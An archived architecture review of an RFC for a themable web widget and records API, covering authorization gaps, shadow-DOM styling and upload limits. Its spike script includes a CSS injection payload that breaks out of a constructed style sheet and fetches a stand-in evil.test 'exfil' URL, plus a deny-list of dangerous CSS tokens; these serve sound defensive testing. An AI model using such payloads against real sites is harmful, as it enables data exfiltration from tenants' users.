<!-- Archived from TICK-1397, comment 01a259a5-ba81-7c47-b65c-28c9928d46b8 (critique of RFC-033). -->

**Technical Architect: critique round 1 on RFC-033 rev 0**

**VERDICT: CHANGES REQUESTED.** One blocking finding (D7 does not close the hole it describes). Three non-blocking findings, all settled by a spike I ran this turn (T1–T3, below), that rev 1 must write into D2, D4 and D5. D1, D3 and D8 hold.

Checked against `main` at `3bde294a1`.

## Findings

| # | Mechanism | Verdict | Evidence |
|---|---|---|---|
| **TA-1** | D7: `who` on a transition, with the requester still sending `patchRecord` with `state` | **blocking** | **Known:** `patchRecord` needs the `write` op on both the row before and the row after the write (`internal/records/pipeline/pipeline.go:1044-1052`). Field masks only stop writes for named Groups or Users (`internal/authz/acl.go:112-115`, "Requester … in a mask never match"). So a requester who has `write` in order to reopen can still write every field that has no mask. D7 adds a check on *which* transition they take, not on *what else* they write. A `Where: state in […]` rule cannot fix this either: it has to admit the target state as well, so the requester stays writable in that state too. |
| TA-2 | D7: is `requester` a subject ADR-010 already understands? | **confirmed sound** (type level) | **Known:** `authz.Subject` already has `Requester bool` ("matches when the caller is records.requester_id", `acl.go:76-77`), resolved by the same `plan` step as rules. A transition's `who` can reuse `Subject` as it is. Security still owns sign-off on whether this needs an ADR-010 amendment. |
| TA-3 | D7: the "transitions I may take" read | **non-blocking** | **Inferred:** this is a check on one record in Go (the `Allows` form). It needs no SQL form, so the rule that Go and SQL must agree (`acl.go:27-36`, P3-32 fuzz) is not touched. Rev 1 should say so, and should rule out "list the records where I can reopen" (that would need a SQL form for `who`). The list is advisory only: the write re-checks it. |
| **TA-4** | D5: the theme applied as a constructed style sheet, with "CSP `style-src 'self'` holds" | **non-blocking** (rev 1 must change the text) | **Known (spike T3, 3 engines):** CSP does not cover constructed sheets. There were 0 violations under `style-src 'self'`. If the theme is built by string concatenation (`replaceSync(":root{--x: "+v+"}")`), a value of `red} #bg{background-image:url(http://evil.test/…)} :root{--z:1` breaks out of the rule (1 rule becomes 3), and the browser fetches the URL. `CSSStyleDeclaration.setProperty(name, v)` rejected the same value (the value stayed empty) and added no rule. A `url()` value passed through `setProperty` was accepted and fetched. Only the console's `img-src 'self' data:` (ADR-013 D4) blocked it. So the value grammar is the **only** control, and `img-src`/`default-src` is the backstop. CSP is not a control here. |
| **TA-5** | D4: the widget's default look from `@nava/tokens` | **non-blocking** (contract rule) | **Known (spike T1):** if the widget declares defaults on `:host` (`:host{--nava-color-text: …}`), they override a tenant's `:root{--nava-*}` theme in all 3 engines: the tenant's red rendered as the widget's blue. Defaults written as `var(--nava-x, <default>)` fallbacks let the tenant's value through. v1 already does this (`widget/src/styles.ts`). A selector on the element itself (`nava-a{…}`) beats `:host`. |
| **TA-6** | D2: `::part()` across elements nested inside each other | **non-blocking** (answers §7 Q3 technically) | **Known (spike T2):** `outer::part(btn)` does **not** reach a part inside a nested element's shadow root unless that element carries `exportparts="btn"`. This held in all 3 engines. If `<nava-request>` is built from nested `<nava-comments>`/`<nava-history>` elements, every inner part must be re-exported, and that list becomes part of the D9 contract. The simpler path: one shadow root per public element and no nested custom elements inside it (v1's shape). |
| TA-7 | D5: one value per token | **non-blocking** | **Known:** `ui/tokens.css` has a dark mode through `prefers-color-scheme` (ADR-013 D1). A `name → value` map cannot hold two values. Rev 1 should either use `{light, dark}` per token or state that a tenant theme turns dark mode off. |
| TA-8 | D6: uploads through the existing API path | **non-blocking**, supports the split | **Known:** `StrictBody` reads every request body into memory, up to `idempotency.MaxBodySize = 1 MiB` (`internal/platform/apihttp/apihttp.go:123`, `internal/platform/idempotency/idempotency.go:108`), and answers `max_size` above that. A 2 MiB screenshot sent as multipart fails today. `compose.yaml` has no object store and no scanner image. Both would be new images to mirror for air-gapped installs. |
| TA-9 | S1: framework interop | **verify-by-spike** (keep it, widen it) | **Inferred:** v2 registers its elements when the module is imported (`sideEffects` in `widget/package.json`). Server rendering in Next.js, Nuxt or Angular imports modules in Node, where `HTMLElement` does not exist. **Pass:** the four frameworks render and handle events as S1 says, **and** `import` under each SSR framework does not throw (or the docs require a client-only import). **Fail →** guard `customElements.define` behind `typeof window`. No dispute yet, so it can run at plan time. |
| TA-10 | D8: "mine" through `filter[requester]` | **confirmed sound** | **Known:** the index `records_list_requester` exists (`db/migrations/20261109140400_records_list_requester.sql`). Rows are scoped by the ACL (`Subject.Requester` / `Cond{caller: self}`). The filter only narrows them, so `filter[requester]=<someone else>` cannot show more than that ACL already allows. |
| TA-11 | D1, D3, D9 | **confirmed sound** | v1 already ships the shape: `attachShadow` + `adoptedStyleSheets` only, no `<style>` (`widget/src/element.ts:33-34`); events use `bubbles: true, composed: true`; the CI host CSP is `script-src 'self' <platform>; style-src 'self'` (`widget/e2e/fixtures.ts:40`); the bundle is one chunk with SRI (ADR-007 D7). v2 keeps all of it. |

## Proposed text for rev 1

**D7 (replaces the transition paragraph):**
> A transition gains an optional `who` (an ADR-010 `Subject`, `requester` included). A state change goes through `POST /api/v1/records/{entity}/{id}/transitions` with body `{ "to": "<state>" }`, plus `If-Match` and `Idempotency-Key`. That route changes `state` only. It needs `read` on the record plus a match on the transition's `who`, **not** the `write` op. It runs through the write pipeline (I4) and is audited with `via_client_id`. A `patchRecord` that changes `state` still needs `write`, and it must also match `who` when the transition has one. A transition with no `who` behaves as it does today. `GET …/transitions` lists the transitions the caller may take on that record. It is evaluated in Go only and is advisory: the write checks again.

**D5 (replaces "applies it as a constructed style sheet (CSP `style-src 'self'` holds)"):**
> The hosted portal applies each token with `CSSStyleDeclaration.setProperty(name, value)` on one rule of a constructed sheet. It never builds CSS text from tenant values. CSP gives no protection for constructed sheets (spike T3). The server-side value grammar is the only control, and the portal's `img-src 'self' data:` is the backstop. The grammar has no `url(`, no `\`, no `;{}`, no `/*`, no `@`, and no `expression`/`image-set`/`attr(`. The client checks each value against the same grammar before calling `setProperty`.

**D4 (add):**
> The widget never declares `--nava-*` on `:host` or inside its shadow root. Defaults are only `var(--nava-x, <default>)` fallbacks, generated from `@nava/tokens` at build time. CI test: a `:root` token set by the host page changes the widget's computed style.

**D2 (add):** each public element has one shadow root and no nested custom elements. If nesting is ever needed, `exportparts` re-exports every inner part and the list is part of the D9 contract.

## §7 answers

1. **D6 as its own ADR: agree.** Storage port, object store image, scanner image, streaming upload (outside the 1 MiB `StrictBody` buffer, so `Idempotency-Key` cannot hash the body and needs another design, such as a two-step upload with a hash in the declare step), quotas, and blob GC on purge. Each of these is a decision. A2 should depend on it. Until that ADR's API ships, `<nava-request>` leaves out the attachments part and `nava-attached`.
2. (Security owns this.) The type fits (TA-2). The blocking part is the op model (TA-1).
3. Technically: one shadow root per element (TA-6). How to split the elements is the UX Design Lead's call.
4. **One major version is enough** if the 7 v1 names are the `--nava-*` properties in `styles.ts`. A fallback chain `var(--nava-new, var(--nava-old, d))` costs nothing at runtime. If `@nava/tokens` keeps those 7 names, no alias is needed at all. Rev 1 should list old → new names.

## Spike T1–T3 report

**Verdict:** settled. CSP does not cover constructed sheets, `setProperty` resists breakout where concatenation does not, `:host` defaults hide the host page's theme, and `::part` needs `exportparts` to reach nested elements.
**Hypotheses (stated before running):** T1: a `:host` declaration of a token beats the host page's inherited `:root` value. T2: `::part` does not cross a nested shadow root without `exportparts`. T3: `style-src 'self'` does not block constructed sheets, concatenation allows breakout, and `setProperty` does not.
**Setup:** `playwright@1.65.2` (the version `widget/` pins), Chromium 159.0.8154.6, Firefox 159.0, WebKit 27.2, headless, Windows 11. Each page ran under two CSPs: the widget host fixture (`script-src 'self'; style-src 'self'`) and ADR-013 D4's console CSP.

**Raw results:** the same in all 3 engines and both CSPs, except for the exfil request.

| Probe | Result |
|---|---|
| T1 `:root` red vs `:host` default blue | blue (host theme lost) |
| T1 `:root` red vs `var(--x, blue)` fallback | red |
| T1 `nava-a.direct{green}` vs `:host` | green |
| T2 `::part(btn)`, nested, no `exportparts` | not applied (`rgb(0,0,0)`; WebKit `rgba(0,0,0,0.8)`) |
| T2 the same with `exportparts="btn"` | applied (red) |
| T3 concatenated value → rule count | 3 (breakout) |
| T3 `setProperty` with the same value | rule count 1, value `""` |
| T3 constructed sheets adopted under `style-src 'self'` | yes, 0 style violations |
| T3 `url(http://evil.test/…)` fetched, widget host CSP | **yes** (`/exfil-var`, `/exfil-concat`) |
| T3 the same under the console CSP (`img-src 'self' data:`) | none (blocked) |

**Rerun:** `npm i playwright@1.65.2 && node spike.mjs`. No CPU slot is needed: 6 page loads.

<details><summary>spike.mjs</summary>

```js
import { chromium, firefox, webkit } from "playwright";
const PAGE = `<!doctype html><html><head><link rel="stylesheet" href="/host.css"></head><body>
<nava-a id="a"></nava-a><nava-b id="b"></nava-b><nava-a id="c" class="direct"></nava-a>
<nava-outer id="o1"></nava-outer><nava-outer id="o2" exp></nava-outer>
<div id="bg">x</div><script type="module" src="/app.js"></script></body></html>`;
const HOST_CSS = `:root{--nava-color-text: rgb(255, 0, 0)}
nava-a.direct{--nava-color-text: rgb(0, 128, 0)}
nava-outer::part(btn){color: rgb(255, 0, 0)}`;
const APP = `
const s = (css) => { const x = new CSSStyleSheet(); x.replaceSync(css); return x; };
customElements.define("nava-a", class extends HTMLElement { constructor(){ super();
  const r = this.attachShadow({mode:"open"}); r.adoptedStyleSheets=[s(":host{--nava-color-text: rgb(0, 0, 255)} p{color:var(--nava-color-text)}")];
  r.innerHTML = "<p>t</p>"; }});
customElements.define("nava-b", class extends HTMLElement { constructor(){ super();
  const r = this.attachShadow({mode:"open"}); r.adoptedStyleSheets=[s("p{color:var(--nava-color-text, rgb(0, 0, 255))}")];
  r.innerHTML = "<p>t</p>"; }});
customElements.define("nava-inner", class extends HTMLElement { constructor(){ super();
  const r = this.attachShadow({mode:"open"}); r.innerHTML = '<button part="btn">b</button>'; }});
customElements.define("nava-outer", class extends HTMLElement { constructor(){ super();
  const r = this.attachShadow({mode:"open"});
  r.innerHTML = this.hasAttribute("exp") ? '<nava-inner exportparts="btn"></nava-inner>' : "<nava-inner></nava-inner>"; }});
const col = (el) => getComputedStyle(el).color;
const out = {};
out.T1_root_theme_vs_host_default = col(document.querySelector("#a").shadowRoot.querySelector("p"));
out.T1_root_theme_vs_fallback = col(document.querySelector("#b").shadowRoot.querySelector("p"));
out.T1_selector_on_element_vs_host_default = col(document.querySelector("#c").shadowRoot.querySelector("p"));
const btn = (id) => document.querySelector(id).shadowRoot.querySelector("nava-inner").shadowRoot.querySelector("button");
out.T2_part_nested_no_exportparts = col(btn("#o1"));
out.T2_part_nested_exportparts = col(btn("#o2"));
const evil = "red} #bg{background-image:url(http://evil.test/exfil-concat)} :root{--z:1";
const t1 = new CSSStyleSheet();
try { t1.replaceSync(":root{--nava-color-bg: " + evil + "}"); out.T3_concat_rules = t1.cssRules.length; } catch(e){ out.T3_concat_rules = "threw " + e; }
const t2 = new CSSStyleSheet(); t2.replaceSync(":root{}");
t2.cssRules[0].style.setProperty("--nava-color-bg", evil);
out.T3_setProperty_rules = t2.cssRules.length;
out.T3_setProperty_value = JSON.stringify(t2.cssRules[0].style.getPropertyValue("--nava-color-bg"));
const t3 = new CSSStyleSheet(); t3.replaceSync(":root{}");
t3.cssRules[0].style.setProperty("--nava-bg-img", "url(http://evil.test/exfil-var)");
document.adoptedStyleSheets = [t1, t3, s("#bg{display:block;width:10px;height:10px} #bg{border-image: none} body{background-image: var(--nava-bg-img)}")];
out.T3_constructed_allowed = document.adoptedStyleSheets.length === 3;
await new Promise(r => setTimeout(r, 800));
window.__out = out;`;
async function run(bt, csp) {
  const browser = await bt.launch(); const page = await browser.newPage();
  const exfil = []; const violations = [];
  page.on("console", (m) => { if (/Content Security Policy|CSP/i.test(m.text())) violations.push(m.text()); });
  await page.route("**/*", async (route) => {
    const p = new URL(route.request().url()).pathname;
    if (p.startsWith("/exfil")) { exfil.push(p); return route.fulfill({ status: 204 }); }
    const body = p === "/" ? PAGE : p === "/host.css" ? HOST_CSS : p === "/app.js" ? APP : "";
    const ct = p === "/" ? "text/html" : p.endsWith(".css") ? "text/css" : "text/javascript";
    return route.fulfill({ status: 200, body, headers: { "content-type": ct, "content-security-policy": csp } });
  });
  await page.goto("http://spike.test/");
  await page.waitForFunction(() => window.__out, null, { timeout: 10000 });
  const out = await page.evaluate(() => window.__out); await browser.close();
  return { ...out, exfil_requests: exfil.join(",") || "none", csp_violations: violations.length };
}
const CSPS = {
  widget_host_fixture: "script-src 'self'; style-src 'self'",
  console_adr013_d4: "default-src 'none'; script-src 'self'; style-src 'self'; img-src 'self' data:; font-src 'self'; connect-src 'self'",
};
for (const [name, bt] of [["chromium", chromium], ["firefox", firefox], ["webkit", webkit]])
  for (const [cn, csp] of Object.entries(CSPS)) console.log(name, cn, JSON.stringify(await run(bt, csp)));
```
</details>

**Open question for the Solution Architect and Security (Inferred, not blocking):** the hosted portal knows the tenant only after sign-in (I2). The theme therefore applies only after sign-in. Theming the pre-sign-in screen would need a public theme read keyed on host or org alias, which is a new way to derive the tenant without a token. Rev 1 should say "after sign-in only" or raise that read explicitly.
